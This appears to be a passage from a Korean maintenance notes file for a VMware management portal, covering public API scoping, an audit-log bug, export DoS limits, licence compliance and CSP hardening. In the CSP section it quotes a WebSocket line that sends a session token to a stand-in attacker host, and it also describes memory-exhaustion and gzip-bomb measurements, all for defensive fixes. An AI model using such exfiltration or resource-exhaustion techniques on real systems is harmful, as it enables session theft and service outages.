    404·429·200 전 경로를 HTTP 로 돌렸고** 투사 계약·범위 403·내부 집계 대조(17항목)·평문
    미노출·Chromium 1440/400 을 실측했다. **실제 외부 포탈이 이 API 를 소비하는 것은 확인하지
    못했다** — 첫 연동에서 `GET /api/v1/` 카탈로그와 `openapi.json` 을 상대가 읽는지로 확인할 것.
  - ⚠⚠ **v3.42.0 2차(경로 9개 — 실제 릴리스 v3.43.0 · 코드 · 테스트 표지는 v3.42.0)의 규약 — 새 경로를 더할 때도 같다**(`test/publicApi3420.test.js`):
    ① **새 경로는 기존 분류에 넣지 않는다** — 넣으면 이미 발급한 키가 관리자 조작 없이 더 민감한 데이터(이름 · IP)를 본다. 새 분류를 만들어 키마다 켜게 한다.
    ② 행은 `routes/publicApiRows.js` 가 **내부 화면과 같은 판정 함수**로 만들고(라이선스 `vcenterLicenseRows` · 스냅샷 `snapshotToolView` · 백업 `backupSummaryRowsFor` ·
       전력 `powerTotal`+`powerSummaryOf` · GPU `buildGpuInventory` · 클러스터 `analyzeClusters`) 테스트가 행 수를 대조한다. 그 파일은 routes/ 안에 둔다(원천이 라우트 파일 — 의존 방향 ①).
    ③ `?vcenterId` 는 **범위 밖과 없는 id 를 같은 404**(`unknown-vcenter` — 응답이 글자까지 같다). 쿼리 형식 오류는 400 `bad-query`(조용히 기본값 금지).
    ④ 5,000 행을 넘을 수 있는 목록은 `?offset=&limit=` 쪽 나눔(id 순 · `meta.nextOffset` · `snapshotAt`) — `capped()` 의 잘림 표기만으로 끝내지 않는다.
    ⑤ 중첩 객체(policy · rpo · servers …)도 필드를 하나씩 고른다 — 투사(`project`)는 최상위 키만 본다.
    ⑥ 못 읽은 값은 null — 화면이 '—' 로 보이는 경우와 같은 판정(전력 `powerRowOf` ↔ 웹 `powerCatKw/powerTotalKw` 대조).
    ⑦ 손으로 쓴 문서(`docs/API-PUBLIC.md`)에 전체 라우트 수를 적지 않는다 — 820 · 686 이 v3.41 까지 낡은 채 남았다. 공개 경로 · 분류 수는 테스트가 카탈로그와 대조한다.

- ⚠⚠ **무인증으로 열리는 면을 새로 만들지 말 것 — v2.564 의 공개 API 안내 페이지는 v2.565 에 철회됐다**
  (사용자 지시 "무인증으로 만드는 작업은 취소". 삭제된 것: `routes/publicDocs.js` ·
  `publicapi/{samples,docsSettings}.js` · 웹 `views/ApiDocs.jsx`·`apiDocsText.js` ·
  설정 › 연동 키의 on/off 스위치 · 로그인 화면의 '⇗ API 안내' 링크):
  - **되살리지 말 것.** v2.564 는 "운영 데이터가 한 바이트도 나가지 않는다"(합성 샘플만 · 스냅샷
    import 금지 · 목 vCenter 이름 0건)를 실제 HTTP 로 확인하고 만든 것이었지만, 사용자는
    **그 판단 기준 자체를 받지 않았다** — 이 포탈에서 **로그인 없이 열리는 면을 늘리는 것**이
    정책상 허용되지 않는다. '데이터가 안 샌다' 는 근거로 무인증 라우트를 정당화하려 하지 말 것.
  - **연동 문서는 계속 있다** — `docs/API-PUBLIC.md`(저장소 문서)다. 포탈이 **런타임에 무인증으로
    내보내지 않는다**는 점이 다르고, 그것이 이 철회의 전부다. 외부 연동 API(`/api/v1`) 본체와
    키 발급·관리(설정 › 연동 키)는 **그대로 살아 있다**.
  - ⚠ **이미 게시된 릴리스는 되돌릴 수 없다** — 2.564.0 번들이 현장에 있을 수 있으므로 릴리스
    노트에서 그 항목을 **지우지 않고** '철회됨' 으로 표시했다. 기록을 지우면 2.564 를 설치한
    현장이 '왜 화면이 사라졌나' 를 알 길이 없다.
  - ⚠ **v2.564 가 발견했던 별건 2개는 살린다**: ① `docs/API-PUBLIC.md` 오류 표에 `internal`(500)
    이 빠져 있던 것(표가 완전한 척하면서 실제로 오는 코드를 빠뜨렸다 — `publicApi.js:87`)
    ② `App.jsx` 의 `hashchange` 리스너가 **조기 return 아래**에 있어 로그아웃 상태에서는 등록되지
    않는다는 사실(지금은 그 경로를 쓰는 화면이 없어 되돌렸지만, **로그인 전에 보이는 화면을
    다시 만들 일이 생기면 이 함정을 먼저 볼 것**).

- ⚠⚠ **`logAudit` 은 옵션 객체 하나로 부른다 — `logAudit(req, …)` 가 감사 로그 화면을 통째로 죽였다**
  (`audit.js` + 라우트 6파일 11곳, v2.569 — 사용자 신고 "감사로그가 에러나고 안되".
  회귀는 `test/auditMiscall2569.test.js`):
  - **증상**: 설정 › 감사 로그가 `Minified React error #31 … object with keys
    {username, role, name, scope, mustEnrollOtp}` 로 **설정 탭 전체**가 죽었다. 그 키 집합은
    `auth/auth.js resolveTokenUser` 의 반환, 즉 **`req.user`** 다.
  - **원인**: `logAudit({ user, action, target, detail, ip })` 는 **첫 인자를 구조분해**하는데
    라우트 11곳이 `logAudit(req, '액션', {…})` 로 불렀다 — `user = req.user`(객체)가 그대로
    `audit.ndjson` 에 저장됐고, 화면이 `{e.user}` 와 `<option>{u}</option>` 로 렌더하다 죽었다.
    · ⚠ **더 나쁜 것 — `action` 도 함께 잃었다**(`req.action` 이 undefined → JSON 에서 탈락).
      즉 그 기록들은 **누가·무엇을 했는지 둘 다** 없다. 감사 로그의 존재 이유가 사라진 셈이다.
    · 오용 지점은 전부 v2.520~2.552 에 새로 들어온 라우트다 — `horizonSessions`(2) ·
      `bmUsage`(3) · `curUser`(2) · `storageMon`(1) · `linkCheck`(2) · `edgeLog`(1).
  - ⚠⚠ **방어선은 둘이고 둘 다 유지할 것**: ① **쓰기**(`logAudit`) 가 `auditStr` 로 전 필드를
    문자열로 굳히고 오용 형태(`headers`+`method` 가 있는 객체)를 만나면 **`console.warn` 으로
    드러낸다**(조용한 통과 금지 — v2.549 규약) ② **읽기**(`listAudit`) 도 같은 소독을 한다.
    쓰기만 고치면 **이미 저장된 줄**이 계속 화면을 죽이고(운영 파일은 우리가 고칠 수 없다),
    읽기만 고치면 새 줄이 계속 오염된다.
  - **값을 지어내지 않는다** — 객체가 오면 `username` 이 있을 때만 그것을 쓰고, 없으면
    `(형식 오류)` 다. 소실된 `action` 은 빈 문자열이고 화면이 **`작업 미기록`** 으로 그 사실을
    말한다(빈칸으로 두면 화면 결함처럼 읽힌다).
  - ⚠ **A/B 로 확정했다** — 수정 전 코드로 되돌려 같은 데이터를 띄우니 Chromium 에서
    `React error #31` 이 그대로 재현됐고(에러박스 true · 표 없음), 수정 후에는 3행이 정상
    렌더된다(에러 0). 추측이 아니라 재현이다.
  - ⚠ **왜 못 잡았나**: `logAudit` 은 반환값이 없고 실패해도 `catch {}` 라, 오용해도 **라우트는
    정상 200 을 돌려준다**. 테스트도 감사 *파일 내용* 을 보지 않았다. 그래서 회귀 테스트가
    **소스 전수 스윕**(`logAudit(req` 0건)까지 함께 고정한다 — 주석 제거 시 **개행을 보존**할 것
    (지우면 줄 번호가 밀려 엉뚱한 줄을 지목한다 — 이 테스트 초판의 실제 오탐).
  - ⚠ **라우트 파일을 고치면 `node scripts/api-doc.mjs` 를 돌릴 것**(v2.563 규약) — 이번에도
    줄 번호가 밀려 `apiDoc2563.test.js` 2건이 깨졌다.

- ⚠⚠ **무거운 내보내기(exceljs)는 동시 1건 가드가 **없으면 포탈을 죽인다** — `util/exportBusy.js`
  하나를 쓸 것**(v2.575 전수 감사에서 **실측으로 확정한 가용성 취약점**):
  `GET /api/tools/ipam.xlsx` 는 워크북을 통째로 메모리에 조립하는데 가드가 없었다. 실측 —
  순차 80회에 RSS 1.56GB → **2.62GB**(유휴 60초 뒤 728MB 로 회수되므로 **누수는 아니다**),
  **동시 5개에 728MB → 2.45GB**, 그리고 전수 퍼징 중 실제로
  `FATAL ERROR: Ineffective mark-compacts near heap limit`(8GB)으로 **프로세스가 죽었다**.
  게이트는 `requirePerm('tools')` 뿐이고 **operator 는 `tools` 를 기본 보유**하므로
  저권한 계정이 중앙 포탈을 내릴 수 있었다. 형제 라우트 `/tools/waste/export` 는 v2.500 부터
  같은 가드를 갖고 있었는데 여기만 빠져 있었다 — **20줄을 복사하면 다음 내보내기에서 또 빠진다.**
  · `acquireExport(name, req)` → 실패면 **409 `export_busy`**, `release()` 는 반드시 `finally` 에서.
  · 진행자 계정명은 **본인일 때만** 밝힌다(v2.500 감사 L-2 — 계정 열거 단서).
  · 수정 후 실측: 동시 5개 → 178MB → **550MB**(1건 200 · 4건 409), 순차 1회는 그대로 200.
- ⚠⚠ **`req.query` 의 값은 항상 문자열이다 — 입구에서 고정한다**(`util/queryNormalize.js`, v2.575 BUG-22):
  express 4 기본 파서(qs)는 `?id[a]=1` 을 **객체**, `?id=a&id=b` 를 **배열**로 만든다. 라우트는
  거의 전부 문자열을 가정하므로 `.toLowerCase is not a function` 이나 SQLite 바인드 오류
  (`Unknown named parameter 'a'`)로 **500** 이 난다. 퍼징 실측(GET 375경로 × 파라미터 119 ×
  2형태 = **89,250요청**)에서 **7경로 22건**이었다. 라우트마다 `String(...)` 을 덧붙이는 대신
  미들웨어가 모양을 고정한다 — 그래야 **다음에 추가되는 라우트가 자동으로** 보호된다.
  · 배열은 **마지막 값**(HTTP 관례), 객체는 **버린다**(`[object Object]` 로 억지 변환하면
    그것이 검색어·식별자로 들어가 **오류 없이 틀린 조회**가 된다), `__proto__` 류 키는 차단.
  · ⚠ **모든 라우터보다 앞에** 마운트할 것. 배열 쿼리를 받는 라우트를 새로 만들려면 이 모듈을 먼저 볼 것
    (도입 시점에 `Array.isArray(req.query…)` 는 저장소 전체에 **0건**이었다).
- ⚠⚠ **오픈소스 라이선스 준수는 '생성물' 로 관리한다 — 손으로 적은 고지는 다음 릴리스에 낡는다**
  (`scripts/third-party-notices.mjs` → `web/public/THIRD-PARTY-NOTICES.txt` · 루트 `LICENSE` ·
  회귀는 `test/license2576.test.js`, v2.576 — 사용자 질문 "저작권이나 라이선스를 침해했는지 확인"
  에서 **확정 위반 2건**을 찾아 고쳤다):
  - ⚠⚠ **F1(확정) — 서브셋 폰트가 예약 폰트 이름을 쓰고 있었다.** `fontTools` 로 직접 디코드해
    확정: `web/src/vendor/pretendardKsxFont.js` 는 상류 Pretendard **가변폰트(글리프 14,757)**
    를 **2,918 글리프 정적 인스턴스**로 줄인 것인데 `name` 테이블 패밀리명이 **`Pretendard`**
    그대로였다. `Pretendard-OFL.txt:2` 가 **"with Reserved Font Name Pretendard"** 를 선언하고
    OFL 1.1 의 "Modified Version" 정의는 *"adding to, **deleting**, or substituting … **by
    changing formats**"* 이므로 **글리프 삭제와 가변→정적 변환 양쪽 모두** 해당한다. 3조가
    수정본의 예약 이름 사용을 금지한다 → **`DVC Sans KSX`**(nameID 1/3/4/6)로 바꿨다.
    ⚠ **nameID 0(원저작자 저작권)은 지우지 말 것** — OFL 1조가 보존을 요구한다.
    ⚠ **jsPDF 별칭도 예약 이름이면 안 된다**(그 값이 PDF 의 폰트 리소스 이름이 된다) —
    `reportExport.js` 의 `addFont`/`setFont` 를 `'Pretendard'` 로 되돌리지 말 것.
    폰트를 다시 서브셋하면 이 이름 규칙을 **다시 적용**할 것.
  - ⚠⚠ **F2(확정) — 배포 산출물에 라이선스 사본이 없었다.**
    `packaging/offline/build-package.sh:114` 는 **`web/dist` 만** 복사한다 — `web/src` 는 패키지에
    들어가지 않으므로 `web/src/vendor/Pretendard-OFL.txt` 는 **고객에게 배포되지 않았다**(실측:
    `web/dist` 전체 grep `"Open Font License"` **0건**, 서브셋 TTF 에 nameID 13/14 도 없음).
    OFL 2조가 허용하는 세 경로(stand-alone text / human-readable headers / **machine-readable
    metadata fields**)가 **전부 비어 있었다.** → nameID 13·14 주입 +
    **`web/public/THIRD-PARTY-NOTICES.txt`**(vite 가 `web/dist` 로 복사 ⇒ 웹 배포와 오프라인
    패키지 **양쪽** 포함) + About 화면 링크. **`web/src` 에만 두면 배포되지 않는다** — 새 라이선스
    문서는 `web/public` 에 둘 것.
  - **F3 — minify 가 고지 주석을 지운다**(실측: `web/dist/assets/*.js` 118개에 `@license` 16건 ·
    `Copyright` 12건뿐인데 번들에는 d3 계열·recharts·dompurify·pako·guacamole-common-js·jspdf 가
    들어 있다). MIT·ISC·BSD 는 공통으로 사본마다 고지 동봉을 요구한다 → 생성기를 두고 CI 가
    `--check` 한다(`api-doc.mjs` 와 같은 관례). ⚠ **못 읽은 것을 조용히 넘기지 않는다** — 설치되지
    않은 의존성이 있으면 **종료코드 1 이고 문서를 쓰지 않는다**(`docsGen2452` 사고).
    **의존성을 추가·제거하면 `node scripts/third-party-notices.mjs` 를 돌릴 것.**
  - **F4 — `buffers@0.1.1` 은 라이선스 선언이 어디에도 없다**(`exceljs → unzipper → binary →
    buffers`). 오프라인 패키지가 `server/node_modules` 를 `cp -a` 로 **그대로 재배포**하므로
    허락 근거 없이 재배포되는 상태다. `precond@0.2.3` 은 README 에만 MIT. **숨기지 말 것** —
    고지 파일의 전용 절이 개수와 이름을 적는다(상용 납품 실사 대상).
  - **F5 — 루트 `LICENSE`**: 이 저장소는 **공개**인데 `package.json` 3개가 `private: true` 이고
    `license` 필드도 LICENSE 파일도 없었다. 사유 라이선스 선언 + **"제3자 구성요소는 이 조항의
    영향을 받지 않는다"** + 고지 파일 위치를 적는다.
  - **회귀 테스트는 폰트 바이너리를 실제로 디코드한다**(최소 sfnt `name` 파서) — base64 안의
    테이블은 소스 grep 으로 볼 수 없다. 비어 있는 값을 통과시키지 않도록 `assert.ok(v)` 를 **먼저**
    본다(빈 문자열이면 `!/pretendard/i` 가 공허하게 참이 된다).
  - ⚠ **카피레프트는 0건이다**(479개 전수: MIT 372 · ISC 45 · BSD-3 22 · Apache-2.0 15 · BSD-2 6 ·
    기타 소수. GPL/LGPL/**AGPL**/SSPL/BUSL **없음**. `jszip` 만 `MIT OR GPL-3.0-or-later` 듀얼이고
    MIT 선택). 서버 Apache 패키지(`crc-32`·`readdir-glob`)와 `guacamole-common-js` 는 **NOTICE 파일이
    없어** §4(d) 전파 의무가 발생하지 않는다. **새 의존성을 추가할 때 이 성질을 먼저 확인할 것.**
  - ⚠ **타 프로그램 코드 복사는 없다**(v2.576 확인): CLAUDE.md 가 읽었다고 기록한 외부 소스
    3종은 전부 **사실·필드명·수치 관계**만 참조하고 출처를 밝힌다 — `horizon-mcp`(필드명·상태값) ·
    Dell `PyU4V/tools/openapi.json`(필드 **설명문 5줄** 인용, Apache-2.0) ·
    `Comcast/libstorage`(수치 관계만, 식별자는 합성). **픽스처에 실장비 값을 넣지 말 것**(v2.513).

- ⚠⚠ **CSP 는 기본으로 켠다 — 그리고 `/intro` 만 완화한다**(`index.js` `DEFAULT_CSP`/`INTRO_CSP`,
  v2.577. 회귀는 `test/hardening2577.test.js`):
  - v2.576 까지 주석이 *"인라인 스타일/intro 페이지 호환 이슈로 기본 비활성"* 이라 적고 CSP 를
    통째로 꺼 두었는데 **그것은 측정하지 않은 가정이었다.** Chromium 실측 — 메인 포탈 **21화면
    위반 0건**, 위반은 전부 `/intro` 에서만(외부 CDN 스타일시트 2종 + `dc-runtime` 의 문자열
    `eval`). 두 문제를 묶어 적는 바람에 앱 전체가 무방비로 남아 있었다.
  - **왜 중요한가**: 세션 토큰이 `localStorage` 에 있어 **XSS 한 번이면 그대로 탈취**된다
    (v2.538 기록). CSP 가 없으면 그 위험에 **완화 수단이 하나도 없다.**
  - ⚠ **앱 정책에 `'unsafe-eval'`·`'unsafe-inline' script` 를 넣지 말 것** — 넣는 순간 위 완화가
    사라진다. `style-src 'unsafe-inline'` 은 **필수**다(React 의 `style={{}}` 은 스타일 속성이지
    스크립트가 아니다 — 이것을 빼면 화면이 통째로 깨진다).
  - `/intro` 완화가 안전한 근거: 실데이터·API 와 분리된 셀프부트 정적 데모이고 세션 토큰이 없다
    (v2.577 확인 — 사설 IP 0건·법인 문자열 0건·vCenter 이름 0건). **완화 정책을 앱으로 넓히지 말 것.**
    ⚠ 정정(보안 잔여 11-27 L13): '세션 토큰이 없다' 는 틀렸다 — `/intro` 는 메인 앱과 **같은 출처**라 그 페이지(완화 정책 — `'unsafe-eval'`)의 스크립트가
    localStorage 의 메인 앱 토큰을 읽을 수 있다(기존 · 범위 밖 — `index.js` 주석만 정정했다). 데이터가 없다는 확인은 그대로 맞다.
  - ⚠ **CSP 를 바꿀 때는 A/B 로 회귀 0을 확인할 것** — v2.577 은 `CSP=off` 와 켠 상태의 콘솔
    오류가 **21건으로 동일**함을 확인했다(남은 오류는 이 컨테이너가 외부 CDN 을 막아 생기는 기존
    현상). 탈출구 `CSP=off`·`CSP=<정책>` 을 없애지 말 것.
  - ⚠⚠ **`connect-src` 에 스킴 전체(`ws:` · `wss:` · `http:` · `https:`)나 `*` 를 넣지 말 것**(보안 잔여 11-27 L13 · `util/csp.js` · 회귀 `server/test/secResidual1127Csp.test.js` · 변이 26 중 25):
    v2.577 의 `connect-src 'self' ws: wss:` 는 모든 호스트의 ws/wss 를 열어, 주입된 스크립트가 `new WebSocket('wss://attacker/?t='+token)` 으로 토큰을 내보내도 CSP 를 통과했다
    (Chromium 실측 — 주석은 '같은 출처' 라 적어 코드와 어긋났다). 기본 정책은 `connect-src 'self'` 이고 같은 출처 원격 콘솔(SSH · RDP WS)은 CSP3 `'self'` 가 포함한다.
    구형 WebKit 대비로 **기본 정책일 때만** 검증된 원 Host 헤더의 ws/wss 를 명시로 덧붙인다(`sameHostWsSources` · `withConnectSources` — 형식 밖 · IPv6 리터럴 · 주입 글자는 덧붙이지 않고
    X-Forwarded-Host 는 따르지 않는다 · `/intro` 와 사용자 env 정책에는 붙이지 않는다). 사용자 env `CSP` 는 바꾸지 않고, off 이거나 연결처를 넓게 여는 정책이면 기동 경고 한 줄(`cspEnvNotes`).
    connect-src 는 fetch · XHR · WS 반출만 막는다 — 탐색(`location.href` · `window.open`) 반출 · WebRTC(추정) · 같은 출처 쓰기 경로를 통한 간접 반출은 CSP 로 못 막고 **1차 방어는 script-src** 다.
    웹은 WebSocket 을 `sshWsUrl` · `rdpWsUrl`(location 기준) 두 곳에서만 만든다(시험 C6 스윕 — EventSource · sendBeacon · XHR · 절대 주소 fetch 0). 새 연결처가 필요하면 그 출처만 명시하고 이 스윕을 고친다.
    역방향 프록시는 `proxy_set_header Host $http_host`(포트 유지)를 쓴다 — `$host` 는 포트를 떼어, 기본 포트가 아닌 공개 포트에서 덧붙는 소스가 틀려진다(구형 WebKit 대비책만 조용히 빠진다 · `docs/MAINTENANCE-PAGE.md` 예시 정정).
    남긴 것: 구형 WebKit 근거(201591 → 235873)는 원문 미확인(추정) · 서비스 워커 오프라인 폴백이 옛 헤더를 단 index.html 을 줄 수 있음(네트워크가 없을 때만) · 위험한 env CSP 경고가 점검 화면에는 없음.
  - ⚠ **HSTS 를 기본으로 켜지 말 것**(정직 기록): 이 현장은 IP + 자체서명 접속이 흔한데 HSTS 는
    그 출처의 http 를 **영구히** 막는다. 현재의 '실제 https 일 때만' 조건을 유지한다.
  - ⚠ **정직 기록**: `/intro` 는 외부 CDN(jsdelivr·Google Fonts)에 의존한다 — 폐쇄망에서는 글꼴만
    안 받아지고 기능은 동작하지만, 공급망 관점에서는 **공개 페이지의 외부 의존**이다(별건).

- ⚠ **압축 해제에는 예외 없이 `maxOutputLength`**(v2.577 — v2.488 L-1 의 형제 경로 누락):
  `upgrade/archive.js` 는 v2.488 에 상한을 받았는데 `backup/service.js` 의 `gunzipSync` 2곳은
  빠져 있었다. 실증 **100KB gzip → 100MB(증폭 1,029배)**. ⚠ 정직 기록 — `parseUploadedArchive` 를
  부르는 라우트는 **없어서** 지금 도달 가능한 취약점은 아니었다(잠재). 이름이 'Uploaded' 이고
  업로드 라우트를 붙이는 순간 상한 없는 경로가 되므로 먼저 막았다.
  · ⚠ **소스 검사 정규식에 `[^)]*` 를 쓰지 말 것** — `gunzipSync(fs.readFileSync(p), {...})` 의
    **첫 `)` 에서 잘려** 상한이 있는 호출을 '없다' 고 오판한다. v2.535 가 `chmodSync(FILE(), 0o600)`
    으로 **똑같은 실수**를 기록해 두었는데 v2.577 초판이 그대로 반복했다(자기 테스트가 잡았다).
    괄호 깊이로 잘라낼 것.

- ⚠⚠ **v2.633 — 손상 보존본만 남은 중앙 설정 파일은 관리자가 '기본값으로 확정' 한다. 나이로 자동 해제하지 않는다**
  (`util/settingsLoadError.js confirmSettingsDefault` + `POST /tools/service-check/settings-files/confirm` + 웹 `DavinciChecks.jsx`·
  `settingsFileConfirmText.js`, 사용자 선택 "진행"(추천 ③). 회귀 `server/test/audit2633.test.js` — 13개 파일 실제 확정 · 변이 3/3):
  - 해제는 곧 기본값(대개 꺼짐)을 전 엣지에 배포하는 것이다 — 보존본 나이로 풀면 v2.631 EDGE2631-01 을 시간차로 되살린다.
  - **새 설정 배포 모듈은 `makeSettingsLoadError(fileOf, { label, confirm })`** — confirm 은 그 모듈의 저장 함수로 지금 기본값을 쓴다
    (저장 성공이 곧 `ok()`). 테스트 ① 이 전 호출부의 label·confirm 을 소스로 고정하고 **등록 수 13 을 고정**한다(늘면 FILES 도 갱신).
  - 서버는 등록부에 있는 파일 이름만 받는다(경로 조작 404) · admin + 전체 범위(`settingsFleetOnly`) · 감사 로그 · 보존본은 지우지 않는다 ·
    저장했는데 여전히 못 읽으면 `still-error`(성공이라 말하지 않는다).
  - ⚠ 역할 게이트 테스트는 `AUTH_ENABLED=true` 로 — 꺼져 있으면 requireRole 이 익명(admin)으로 통과시켜 operator 가 200 을 받는다(이번에 실제로 그랬다).
- ⚠⚠ **CLI 계정 관리 메뉴(v2.723) — `server/src/tools/user-admin.js` + 래퍼 `user-admin.sh` → 설치본 `sudo vmware-portal-users`**(사용자 요청 "cli 로 계정 생성 · 특정 계정은
  비밀번호로 로그인 · 계정 편집 · ascii 메뉴"). 회귀 `server/test/userAdmin2723.test.js`(변이 3/3):
  · 계정별 로그인 방식은 **새 저장소를 만들지 않고** 기존 `login-policy-users.txt`(v2.273 사용자별 재정의)를 쓴다 — `securitySettings.setFileLoginPolicy`(그 사용자 줄만 바꾸고 주석·다른 줄 보존, 0600)·
    `loginPolicyOverrideOf`(파일·env 출처 구분). 포탈이 3초 캐시로 다시 읽으므로 **재시작 불필요**. 관리자에게 '비밀번호' 를 지정하면 경고 + 확인.
  · ⚠⚠ 메뉴가 보여 주는 로그인 판정(`userAdminText.loginStateOf`)은 `authenticateLocal`·`isOtpOnlyUser` 규칙을 글로 옮긴 것이다 — **그 규칙을 바꾸면 여기도**.
    테스트가 역할 3 × 비번 × OTP × 방식 4 = 48 조합을 **실제로 로그인해** 대조한다.
  · 계정·비밀번호·OTP 변경은 users.json 직접 쓰기라 **실행 중인 포탈은 재시작해야 안다**(otp-enroll 과 같다) — 끝날 때 재시작을 묻고(래퍼가 root 일 때 종료코드 10 → systemctl restart),
    동작마다 디스크를 다시 읽는다(`auth.reloadUsersFromDisk` — 메뉴를 띄워 둔 사이 포탈 저장을 덮어쓰지 않게). ⚠ users.json 이 아직 없으면 다시 읽지 않는다 —
    다시 시드하며 initial-admin-password.txt 를 다른 값으로 덮어썼다(자체 검증에서 발견). `trusted:true` 신뢰 경로(otp-enroll 과 같은 판단)이지만 데모 역할 고정·수퍼관리자 삭제 불가·마지막 관리자 보호는 그대로.
  · 비밀번호는 화면에 찍지 않는다(TTY 는 입력 숨김, 테스트가 출력에 비밀번호 0 을 고정). 한글 폭은 `dispWidth`(2칸)로 맞춘다 — 글자 수로 맞추면 오른쪽 테두리가 밀린다.
  · 패키지: `build-package.sh` 가 복사, `install.sh` 가 링크, `uninstall.sh` 는 **이 설치본을 가리킬 때만** 링크를 지운다(OTP 링크와 같은 규칙). in-app 업그레이드 설치본은 링크가 없어 `<설치경로>/app/user-admin.sh` 로 실행한다.
- ⚠⚠ **super_admin 은 '저장 역할' 이고 요청 문맥에서는 admin + `superAdmin:true` 다**(`auth/roles.js authzRole`, v2.643 — 사용자 요청
  "super_admin role · noainred 는 super_admin · CSV 가져오기/내보내기는 관리자 이상 · 권한 설정 메뉴에 · super_admin 은 super_admin 만 추가/삭제"):
  - 코드에 `role === 'admin'` 판정이 약 87곳·`requireRole('admin')` 이 수백 곳이라 새 역할을 요청 문맥에 그대로 내보내면 전부 거부된다.
    그래서 `resolveTokenUser`·`authenticateLocal` 이 **접는다**. 저장 레코드를 볼 때만 `isAdminTier(role)` 을 쓴다(마지막 관리자·OTP 강제 판정).
    **새 코드에서 `role === 'super_admin'` 을 req.user 에 대고 비교하지 말 것** — 절대 참이 되지 않는다(`req.user.superAdmin` 을 본다).
  - super_admin 계정의 생성·삭제·역할·비밀번호·OTP 변경과 super_admin 역할 부여는 **요청자의 저장 역할이 super_admin** 일 때만
    (`superAdminGuardDenied`, 코드 `super-admin-only`). 콘솔 도구·중앙 동기화(`trusted`)는 예외지만 **중앙 관리 계정 동기화는 super_admin 을
    만들지도 건드리지도 않는다**. AD 토큰·`AUTH_DISABLED_ROLE` 은 super_admin 이 될 수 없다. `noainred` 는 기동 시 super_admin 으로 올린다.
  - 권한 키 **`data.csv`**(관리 그룹, `adminOnly`+`adminToggle`): operator·viewer 행에서는 항상 빠지고, admin 은 기본 보유이며
    **`matrix.adminDenied` 로 super_admin 만 끌 수 있다**(끄기·되돌리기·기본값 초기화 모두 super_admin). `SCHEMA_VERSION` 3.
    `userHasPermission`: superAdmin → 전부 · admin → adminDenied 외 전부(모르는 키도 통과 — 기존 동작) · 그 외 역할 행.
  - CSV·자유텍스트 가져오기/내보내기/샘플 라우트 약 90곳이 `csvPerm = requirePerm('data.csv')` 다. `server/test/superAdmin2643.test.js` 가
    **라우터 스택을 훑어** CSV 경로 전부에 이 게이트가 있는지(≥80) 고정한다 — 새 CSV 라우트는 게이트를 붙이거나 `NOT_CSV` 에 사유를 적을 것.
    svcmon `/targets/import` 는 JSON 표 입력을 예외로 두는 `csvPermUnlessJson`(fullScopeOnly 뒤), `/targets/csv-schema` 는 스키마 설명이라 열어 둔다.
  - 화면은 `api.canCsv()` 로 CSV 버튼을 **숨긴다**(약 40화면). ⚠ 브라우저에서 표를 CSV 로 만드는 버튼은 **화면 숨김일 뿐**이다 — 데이터는 이미
    화면에 있다(정직 기록). ⚠ svcmon 결과 로그 파일 다운로드(`/svcmon/log/files/:name`)는 게이트하지 않았다(판단 필요로 남김).


  · v2.770(점검 R5-E5): 범위 계정 원격 접속은 **(vcenterId, targetHost) 쌍**으로 판정(`proxy/targetHostScope.js resolveScopedTarget`·`mappingTargetScopeIssue`) — vcenterId 가 비면 일치 객체에서 유일하게 유도하고 모호·범위 밖 중복은 거부,
    유도한 vCenter 로 중계를 고르고 매핑에 저장, WS·/rdp/:id 도 같은 쌍으로 재검사. quick-connect 재사용은 proxyId·vcenterId 일치(소유자 없는 매핑은 admin 만). 매핑 포트는 정수 1~65535, ':' 는 IPv6 대상만.
    인증 off 의 WS 게이트웨이도 HTTP 와 같은 합성 사용자(AUTH_DISABLED_ROLE)로 역할·매핑 판정을 탄다.
  · v2.771(점검 R6-F5): 새 계정 tokenVersion 은 무작위 시작(`initialTokenVersion` — 삭제 후 같은 이름 재생성에 옛 토큰이 살아나지 않게, 기존 계정 값은 불변) · '마지막 관리자' 는 **로그인 수단이 있는** 관리자 계열로 센다(`hasLoginMeans`) ·
    본인 OTP 등록 begin/confirm 도 감사(반복 줄은 계정당 1분 합침). 호스트 접근 자기 잠금 검사는 요청자 IP 를 IPv4-mapped → IPv4 로 정규화(전역 clientIp 는 그대로)·추가 규칙 포트는 범위 겹침 판정. NSX 'Unknown' 지역은 무귀속.
- ⚠⚠ **v2.909 — 헤더 ⌘K 통합 장비 검색 `GET /api/search/inventory`(`routes/api/invSearch.js` · `search/inventory{Index,Access,Query}.js`)는 종류마다 목적 화면과 같은 문지기를 쓴다**.
  ① 판정은 `search/inventoryAccess.js accessPlan` 하나 — 칩 · 개수 · 행 · 출처 오류가 모두 이것을 탄다. 종류별 규칙 `KIND_RULES` 의 권한 키는 App 탭 `perm` · 도구 키와 글자 그대로 같다.
     권한 · 도구가 없는 종류는 응답에 아예 없다. 베어메탈 서버 · 물리 GPU 서버는 목적 화면(서버 분석)이 관리자 전용 API 라 `isAdminDetailUser` 에게만.
  ② **범위 계정**: vCenter 귀속 행만(`allowed.has(row.vcenterId)` — 귀속이 비면 밖) · 스캔 발견 IP 는 밖 · 전체 범위 전용 종류(스토리지 · SAN · 네트워크 스위치 · PDU)는 `locked`(사유만, 개수 · 오류 없음).
     빈 입력의 종류별 개수도 **보이는 행으로 다시 센다** — 색인의 출처 개수(`sources.rows`)는 범위와 무관한 전체 수라 응답에 싣지 않는다. `sn:` 의 부품 개수는 시리얼 조회(전체 범위 전용)를 쓸 수 있는 계정에만.
  ③ **주소 가림**: 비관리자 판본에는 가림 대상 종류의 `addr` · `ips` 를 비우고, 주소가 든 이름 · id 도 비운다(`publicRow`) — 그리고 **가린 주소로는 찾아지지도 않게** 한다:
     `ip:` · 주소 칸뿐 아니라 **주소가 들어 있는 이름 · 보조 이름 · 모델 칸**도 일치에서 빼고(`_nAddr` 류 — 반증 M-1: SAN 이름이 관리 IP 로 떨어진 행을 이름으로 찾아 id ↔ IP 를 복원했다),
     같은 등급 정렬도 가린 행은 원래 이름(=주소) 순으로 세우지 않는다(순서가 주소를 알려 준다).
  ⑤ 범위 계정의 IP 대장 행은 IP관리 화면과 **같은 범위 원장**(`buildIpamRowsShared(snap,'',allowed)`)에서 만든다 — 관리자 판본 원장을 범위로 거르면 원장 규칙(`seenAll`)이 달라 행이 빠진다(반증 L-2).
     베어메탈 귀속은 서버 분석 범위 절단과 같은 함수(`idrac/corpAttribution.js idracServerVcOf`) — 사본을 만들지 않는다(반증 L-1).
  ⑥ 검색어에서 파생한 값(시리얼 정규화 등)은 **요청당 한 번**(반증 M-2 — 행마다 하면 조작한 254자 검색어가 5만 행에서 215ms). 색인 생성은 시간 기준 양보(createYielder).
